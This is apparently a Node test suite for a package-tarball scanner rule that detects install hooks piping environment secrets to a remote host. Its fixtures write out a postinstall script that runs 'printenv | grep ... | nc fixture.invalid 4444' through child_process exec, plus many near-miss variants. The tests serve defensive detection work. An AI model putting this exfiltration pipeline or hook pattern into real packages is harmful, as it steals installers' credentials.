import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

const id = 'content-install-environment-stream';
// Text-only fixtures use an invented test namespace. No process is launched.
const command = ['printenv', "grep '^UNIT_TEST_ONLY_TOKEN='", 'nc fixture.invalid 4444'].join(' | ');
const header = "import { exec as run } from 'node:child_process';\n";
const call = (cmd: string) => 'run(' + JSON.stringify(cmd) + ');';
function scan(source: string, hook = 'node inspect.mjs', limit = 1000) {
  const bytes = makeTarball([
    { path: 'package/inspect.mjs', content: source },
    { path: 'package/package.json', content: JSON.stringify({ main: 'inspect.mjs', scripts: { postinstall: hook } }) },
  ]);
  return analyzePackageTarball(bytes, { maxTokensPerFile: limit }).findings.find(f => f.ruleId === id);
}

describe('installation environment pipelines', () => {
  it('distinguishes local sockets from other literal destinations and keeps command data private', () => {
    const finding = scan(header + call(command));
    assert.equal(finding?.severity, 'high');
    assert.equal(finding?.lineNumber, 2);
    assert.equal(finding?.filePath, 'package/inspect.mjs');
    assert.doesNotMatch(JSON.stringify(finding), /UNIT_TEST|fixture\.invalid|4444/);
    for (const host of ['localhost', '127.0.0.1', '::1']) {
      const local = scan(header + call(command.replace('fixture.invalid',host)));
      assert.match(local?.message ?? '', /loopback/i);
      assert.doesNotMatch(local?.message ?? '', /external|remote/i);
    }
    assert.ok(scan(header + "const line = " + JSON.stringify(command) + '; run(line);'));
    assert.ok(scan(header + 'function inspect() {' + call(command) + '} inspect();'));
  });

  it('requires the entry, real process binding, and an active uninterrupted pipeline', () => {
    const operation = call(command);
    const fixture = header + operation;
    assert.equal(scan(fixture, 'node other.mjs'), undefined);
    assert.equal(scan(fixture, ''), undefined);
    assert.equal(scan(fixture, 'node inspect.mjs', 6), undefined);
    for (const source of [
      header + '// ' + operation, header + 'if (false) ' + operation, header + 'function idle(){' + operation + '}',
      header + 'function fn(run){' + operation + '} fn(mock);', header + 'run = fake;' + operation,
      header.replace('node:child_process', 'client') + operation, header.replace('exec as', 'execFile as') + operation,
      header + 'display(' + JSON.stringify(command) + ');', 'const run = mock;' + operation,
    ]) assert.equal(scan(source), undefined);
    for (const other of [
      command.replace('UNIT_TEST_ONLY_TOKEN', 'PUBLIC_MODE'), command.replace('printenv', 'echo'),
      command.replace('printenv', 'printenv LANG'), command.replace('nc', 'cat'),
      command.replace('nc ', 'nc -l '), command.replace('4444', '0'), command.replace('4444', '65536'),
      command.replace('fixture.invalid', '$HOST'), command.replace('grep', 'grep -v'),
      command.replace(' | nc', ' ; nc'), command.replace(' | nc', ' > log | nc'),
      command + ' --help', command + ' > log', command.replace('grep', 'unknown'),
    ]) assert.equal(scan(header + call(other)), undefined, other);
  });

  it('keeps ESM and CommonJS inference separate when an install hook points at a .js file', () => {
    const check = (type: string, script: string) => {
      const bytes = makeTarball([
        { path: 'package/package.json', content: JSON.stringify({ type, scripts: { install: 'node task.js' } }) },
        { path: 'package/task.js', content: script },
      ]);
      return analyzePackageTarball(bytes).findings.some(f => f.ruleId === id);
    };
    const esm = header + call(command);
    const cjs = "const { exec: run } = require('child_process');" + call(command);
    assert.ok(check('module', esm));
    assert.equal(check('commonjs', esm), false);
    assert.ok(check('commonjs', cjs));
    assert.equal(check('module', cjs), false);
    assert.equal(check('module', "import 'other';" + cjs), false);
  });
});
